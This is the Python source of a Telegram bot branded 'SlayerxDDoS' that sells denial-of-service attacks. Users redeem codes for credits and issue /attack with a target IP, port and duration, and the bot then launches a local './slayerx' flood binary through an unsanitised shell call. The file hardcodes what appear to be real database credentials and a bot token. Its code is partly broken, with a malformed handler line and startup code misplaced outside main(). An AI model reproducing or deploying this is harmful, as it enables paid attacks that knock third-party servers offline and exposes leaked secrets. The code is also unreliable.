import asyncio
import random
import string
import logging
from telegram import Update
from telegram.ext import Application, CommandHandler, CallbackContext, filters, MessageHandler
from pymongo import MongoClient
from datetime import datetime, timedelta, timezone

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# MongoDB Configuration
MONGO_URI = 'mongodb+srv://Vampirexcheats:vampirexcheats1@cluster0.omdzt.mongodb.net/TEST?retryWrites=true&w=majority&appName=Cluster0'
client = MongoClient(MONGO_URI)
db = client['TEST']
users_collection = db['SLAYERXDEV']
redeem_codes_collection = db['redeem_codes']
credit_collection = db['user_credits']

# Bot Configuration
TELEGRAM_BOT_TOKEN = '7987695866:AAHmmWvX8uDO2CuTf3ELTF4hMZe2gimYPAM'
ADMIN_USER_ID = 8412413769  

# Global Variables
cooldown_dict = {}
user_attack_history = {}
valid_ip_prefixes = ('52.', '20.', '14.', '4.', '13.', '100.', '235.')

# ASCII Art and Branding
BANNER = """
╔══════════════════════════════════╗
║      🚀 SLAYERXDDoS BOT 🚀      ║
║    Powered by @Slayerxdev       ║
║      Made by Slayer Owner       ║
╚══════════════════════════════════╝
"""

async def help_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        help_text = f"""
{BANNER}
*🔥 Available Commands:*

*⚡ /start* - Start the bot
*⚡ /attack <ip> <port> <time>* - Launch DDoS attack
*⚡ /redeem <code>* - Redeem premium code
*⚡ /credit* - Check your attack credits
*⚡ /get_id* - Get your user ID

*💀 Made by @Slayerxdev | Slayer Owner*
        """
    else:
        help_text = f"""
{BANNER}
*👑 Admin Commands:*

*⚡ /start* - Start bot
*⚡ /attack* - Launch attack
*⚡ /get_id* - Get user ID
*⚡ /remove <user_id>* - Remove user
*⚡ /users* - List all users
*⚡ /gen <code> <time>* - Generate redeem code
*⚡ /approve <user_id> <credits>* - Approve user with credits
*⚡ /credit <user_id> <credits>* - Add credits to user
*⚡ /redeem* - Redeem code

*💀 Made by @Slayerxdev | Slayer Owner*
        """
    await context.bot.send_message(chat_id=update.effective_chat.id, text=help_text, parse_mode='Markdown')

async def start(update: Update, context: CallbackContext):
    chat_id = update.effective_chat.id
    user_id = update.effective_user.id  
    user_name = update.effective_user.first_name
    
    if not await is_user_allowed(user_id):
        await context.bot.send_message(
            chat_id=chat_id, 
            text=f"{BANNER}\n*❌ You are not authorized! Use /redeem or contact admin.*", 
            parse_mode='Markdown'
        )
        return
        
    user_credit = await get_user_credit(user_id)
    message = f"""
{BANNER}
*🚀 Welcome {user_name}! to SlayerxDDoS Server 🚀*

*💀 Available Commands:*
`/attack <ip> <port> <time>` - Launch powerful attack
`/credit` - Check remaining credits: *{user_credit}*
`/redeem <code>` - Redeem premium code

*🎯 Example:* `/attack 52.123.45.67 80 60`

*⚡ Powered by: @Slayerxdev*
*👑 Made by: Slayer Owner*
    """
    await context.bot.send_message(chat_id=chat_id, text=message, parse_mode='Markdown')

async def remove_user(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*❌ You are not authorized to remove users!*", 
            parse_mode='Markdown'
        )
        return
        
    if len(context.args) != 1:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*⚠️ Usage: /remove <user_id>*", 
            parse_mode='Markdown'
        )
        return
        
    target_user_id = int(context.args[0])
    users_collection.delete_one({"user_id": target_user_id})
    credit_collection.delete_one({"user_id": target_user_id})
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id, 
        text=f"*✅ User {target_user_id} removed completely.*", 
        parse_mode='Markdown'
    )

async def is_user_allowed(user_id):
    user = users_collection.find_one({"user_id": user_id})
    if user:
        expiry_date = user['expiry_date']
        if expiry_date:
            if expiry_date.tzinfo is None:
                expiry_date = expiry_date.replace(tzinfo=timezone.utc)
            if expiry_date > datetime.now(timezone.utc):
                return True
    return False

async def get_user_credit(user_id):
    credit_data = credit_collection.find_one({"user_id": user_id})
    return credit_data['credits'] if credit_data else 0

async def deduct_user_credit(user_id, amount=1):
    current_credit = await get_user_credit(user_id)
    if current_credit >= amount:
        credit_collection.update_one(
            {"user_id": user_id},
            {"$set": {"credits": current_credit - amount}},
            upsert=True
        )
        return True
    return False

async def attack(update: Update, context: CallbackContext):
    chat_id = update.effective_chat.id
    user_id = update.effective_user.id
    
    if not await is_user_allowed(user_id):
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*❌ You are not authorized! Use /redeem to get access.*", 
            parse_mode='Markdown'
        )
        return
        
    # Check user credits
    user_credit = await get_user_credit(user_id)
    if user_credit <= 0:
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*❌ No credits remaining! Contact admin or use /redeem*", 
            parse_mode='Markdown'
        )
        return
        
    args = context.args
    if len(args) != 3:
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*🚀 Usage: /attack <ip> <port> <duration>*\n*Example: /attack 52.123.45.67 80 60*", 
            parse_mode='Markdown'
        )
        return
        
    ip, port, duration = args
    
    if not ip.startswith(valid_ip_prefixes):
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*❌ Invalid IP! Use IPs starting with: 52., 20., 14., 4., 13., 100., 235.*", 
            parse_mode='Markdown'
        )
        return
        
    # Cooldown check
    cooldown_period = 60
    current_time = datetime.now()
    if user_id in cooldown_dict:
        time_diff = (current_time - cooldown_dict[user_id]).total_seconds()
        if time_diff < cooldown_period:
            remaining_time = cooldown_period - int(time_diff)
            await context.bot.send_message(
                chat_id=chat_id,
                text=f"*⏳ Cooldown: Wait {remaining_time}s*",
                parse_mode='Markdown'
            )
            return
            
    # Attack history check
    if user_id in user_attack_history and (ip, port) in user_attack_history[user_id]:
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*❌ Already attacked this IP:Port combination!*", 
            parse_mode='Markdown'
        )
        return
        
    # Deduct credit
    if not await deduct_user_credit(user_id):
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*❌ Credit deduction failed!*", 
            parse_mode='Markdown'
        )
        return
        
    # Update cooldown and history
    cooldown_dict[user_id] = current_time
    if user_id not in user_attack_history:
        user_attack_history[user_id] = set()
    user_attack_history[user_id].add((ip, port))
    
    # Send attack initiation message
    attack_message = f"""
{BANNER}
*💀 ATTACK INITIATED! 💀*

*🎯 Target:* `{ip}:{port}`
*⏰ Duration:* `{duration}s`
*💥 Credits Left:* `{await get_user_credit(user_id)}`

*🚀 Powered by @Slayerxdev*
*🔥 Slayer Owner - Ultimate Power*
    """
    await context.bot.send_message(chat_id=chat_id, text=attack_message, parse_mode='Markdown')

    # Start attack
    asyncio.create_task(run_attack(chat_id, ip, port, duration, context, user_id))

async def run_attack(chat_id, ip, port, duration, context, user_id):
    try:
        # Execute the binary attack
        process = await asyncio.create_subprocess_shell(
            f"./slayerx {ip} {port} {duration} 1024 400",
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )
        
        # Send loading animation
        loading_msg = await context.bot.send_message(
            chat_id=chat_id, 
            text="*⚡ Attack in progress...*", 
            parse_mode='Markdown'
        )
        
        stdout, stderr = await process.communicate()
        
        # Delete loading message
        await context.bot.delete_message(chat_id=chat_id, message_id=loading_msg.message_id)
        
        if stdout:
            logger.info(f"Attack output: {stdout.decode()}")
        if stderr:
            logger.error(f"Attack error: {stderr.decode()}")
            
    except Exception as e:
        await context.bot.send_message(
            chat_id=chat_id, 
            text=f"*⚠️ Attack Error: {str(e)}*", 
            parse_mode='Markdown'
        )
    finally:
        completion_message = f"""
{BANNER}
*✅ ATTACK COMPLETED! ✅*

*🎯 Target:* `{ip}:{port}`
*⏰ Duration:* `{duration}s`
*💥 Credits Left:* `{await get_user_credit(user_id)}`

*🔥 Thank you for using SlayerxDDoS!*
*🚀 Powered by @Slayerxdev*
        """
        await context.bot.send_message(chat_id=chat_id, text=completion_message, parse_mode='Markdown')

async def get_user_id(update: Update, context: CallbackContext):
    user_id = update.effective_user.id 
    message = f"""
{BANNER}
*👤 Your User ID:*
`{user_id}`

*💡 Send this ID to admin for approval*
*🚀 Powered by @Slayerxdev*
    """
    await context.bot.send_message(chat_id=update.effective_chat.id, text=message, parse_mode='Markdown')

async def generate_redeem_code(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*❌ Admin only command!*", 
            parse_mode='Markdown'
        )
        return
        
    if len(context.args) < 1:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*⚠️ Usage: /gen <time> [code] [max_uses]*\nExample: /gen 30d SLayer123 5*", 
            parse_mode='Markdown'
        )
        return
        
    max_uses = 1
    custom_code = None
    time_input = context.args[0]
    
    # Generate or use custom code
    if time_input[-1].lower() in ['d', 'm']:
        redeem_code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=10))
    else:
        custom_code = time_input
        time_input = context.args[1] if len(context.args) > 1 else None
        redeem_code = custom_code
        
    if time_input is None or time_input[-1].lower() not in ['d', 'm']:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*⚠️ Specify time: 30d (30 days) or 60m (60 minutes)*", 
            parse_mode='Markdown'
        )
        return
        
    # Calculate expiry
    if time_input[-1].lower() == 'd':  
        time_value = int(time_input[:-1])
        expiry_date = datetime.now(timezone.utc) + timedelta(days=time_value)
        expiry_label = f"{time_value} day(s)"
    elif time_input[-1].lower() == 'm':  
        time_value = int(time_input[:-1])
        expiry_date = datetime.now(timezone.utc) + timedelta(minutes=time_value)
        expiry_label = f"{time_value} minute(s)"
        
    # Get max uses
    if len(context.args) > (2 if custom_code else 1):
        try:
            max_uses = int(context.args[2] if custom_code else context.args[1])
        except ValueError:
            max_uses = 1
            
    # Save to database
    redeem_codes_collection.insert_one({
        "code": redeem_code,
        "expiry_date": expiry_date,
        "used_by": [],
        "max_uses": max_uses,
        "redeem_count": 0,
        "credits": 10  # Default credits with code
    })
    
    message = f"""
{BANNER}
*✅ REDEEM CODE GENERATED*

*🔑 Code:* `{redeem_code}`
*⏰ Expires:* {expiry_label}
*🎯 Max Uses:* {max_uses}
*💥 Credits:* 10

*🚀 Powered by @Slayerxdev*
    """
    await context.bot.send_message(chat_id=update.effective_chat.id, text=message, parse_mode='Markdown')

async def redeem_code(update: Update, context: CallbackContext):
    chat_id = update.effective_chat.id
    user_id = update.effective_user.id
    
    if len(context.args) != 1:
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*⚠️ Usage: /redeem <code>*", 
            parse_mode='Markdown'
        )
        return
        
    code = context.args[0]
    redeem_entry = redeem_codes_collection.find_one({"code": code})
    
    if not redeem_entry:
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*❌ Invalid redeem code!*", 
            parse_mode='Markdown'
        )
        return
        
    # Check expiry
    expiry_date = redeem_entry['expiry_date']
    if expiry_date.tzinfo is None:
        expiry_date = expiry_date.replace(tzinfo=timezone.utc)  
    if expiry_date <= datetime.now(timezone.utc):
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*❌ This code has expired!*", 
            parse_mode='Markdown'
        )
        return
        
    # Check max uses
    if redeem_entry['redeem_count'] >= redeem_entry['max_uses']:
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*❌ Code reached maximum uses!*", 
            parse_mode='Markdown'
        )
        return
        
    # Check if already used
    if user_id in redeem_entry['used_by']:
        await context.bot.send_message(
            chat_id=chat_id, 
            text="*❌ You already used this code!*", 
            parse_mode='Markdown'
        )
        return
        
    # Update user access and credits
    users_collection.update_one(
        {"user_id": user_id},
        {"$set": {"expiry_date": expiry_date}},
        upsert=True
    )
    
    credit_collection.update_one(
        {"user_id": user_id},
        {"$inc": {"credits": redeem_entry.get('credits', 10)}},
        upsert=True
    )
    
    # Update redeem code usage
    redeem_codes_collection.update_one(
        {"code": code},
        {"$inc": {"redeem_count": 1}, "$push": {"used_by": user_id}}
    )
    
    success_message = f"""
{BANNER}
*✅ REDEEM SUCCESSFUL!*

*💥 Credits Added:* {redeem_entry.get('credits', 10)}
*⏰ Access Until:* {expiry_date.strftime('%Y-%m-%d %H:%M:%S')}

*🚀 You can now use /attack command!*
*🔥 Powered by @Slayerxdev*
    """
    await context.bot.send_message(chat_id=chat_id, text=success_message, parse_mode='Markdown')

async def approve_user(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*❌ Admin only command!*", 
            parse_mode='Markdown'
        )
        return
        
    if len(context.args) != 2:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*⚠️ Usage: /approve <user_id> <credits>*", 
            parse_mode='Markdown'
        )
        return
        
    target_user_id = int(context.args[0])
    credits = int(context.args[1])
    
    # Set expiry (30 days from now)
    expiry_date = datetime.now(timezone.utc) + timedelta(days=30)
    
    # Update user access
    users_collection.update_one(
        {"user_id": target_user_id},
        {"$set": {"expiry_date": expiry_date}},
        upsert=True
    )
    
    # Add credits
    credit_collection.update_one(
        {"user_id": target_user_id},
        {"$set": {"credits": credits}},
        upsert=True
    )
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id, 
        text=f"*✅ User {target_user_id} approved with {credits} credits!*", 
        parse_mode='Markdown'
    )

async def add_credit(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*❌ Admin only command!*", 
            parse_mode='Markdown'
        )
        return
        
    if len(context.args) != 2:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*⚠️ Usage: /credit <user_id> <credits>*", 
            parse_mode='Markdown'
        )
        return
        
    target_user_id = int(context.args[0])
    credits = int(context.args[1])
    
    credit_collection.update_one(
        {"user_id": target_user_id},
        {"$inc": {"credits": credits}},
        upsert=True
    )
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id, 
        text=f"*✅ Added {credits} credits to user {target_user_id}!*", 
        parse_mode='Markdown'
    )

async def check_credit(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    user_credit = await get_user_credit(user_id)
    
    credit_message = f"""
{BANNER}
*💳 YOUR CREDITS*

*💥 Available Credits:* `{user_credit}`
*👤 User ID:* `{user_id}`

*🎯 Each attack uses 1 credit*
*🚀 Powered by @Slayerxdev*
    """
    await context.bot.send_message(chat_id=update.effective_chat.id, text=credit_message, parse_mode='Markdown')

async def list_users(update, context):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="*❌ Admin only command!*", 
            parse_mode='Markdown'
        )
        return
        
    current_time = datetime.now(timezone.utc)
    users = users_collection.find()    
    
    user_list_message = f"{BANNER}\n*👥 USER LIST*\n\n"
    
    for user in users:
        user_id = user['user_id']
        expiry_date = user['expiry_date']
        
        if expiry_date.tzinfo is None:
            expiry_date = expiry_date.replace(tzinfo=timezone.utc)  
            
        time_remaining = expiry_date - current_time
        user_credit = await get_user_credit(user_id)
        
        if time_remaining.total_seconds() <= 0:
            status = "🔴 EXPIRED"
            remaining_time = "0D-0H-0M"
        else:
            status = "🟢 ACTIVE"
            days = time_remaining.days
            hours = time_remaining.seconds // 3600
            minutes = (time_remaining.seconds // 60) % 60
            remaining_time = f"{days}D-{hours}H-{minutes}M"
            
        user_list_message += f"*{status}* | ID: `{user_id}` | Time: {remaining_time} | Credits: {user_credit}\n"

    await context.bot.send_message(chat_id=update.effective_chat.id, text=user_list_message, parse_mode='Markdown')

def main():
    application = Application.builder().token(TELEGRAM_BOT_TOKEN).build()
    
    # Add command handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("remove", remove_user))
    application.add_handler(CommandHandler("attack", attack))
    application.add_handler(CommandHandler("gen", generate_redeem_code))
    application.add_handler(CommandHandler("redeem", redeem_code))
    application.add_handler(CommandHandler("get_id", get_user_id))
    application.add_handler(CommandHandler("users", list_users))
    application.add_handler(CommandHandler("approve", approve_user))
    application.add_handler(CommandHandler("credit", add_credit))
    application.add_handler(command handler("mycredit", check_credit))

logger.info(" SlayerxDDoS Bot is starting...")
logger.info(" Powered by @Slayerxdev")
logger.info("W Made by Slayer Owner")


application.run_polling()

if __name__ == '__main__':
    main()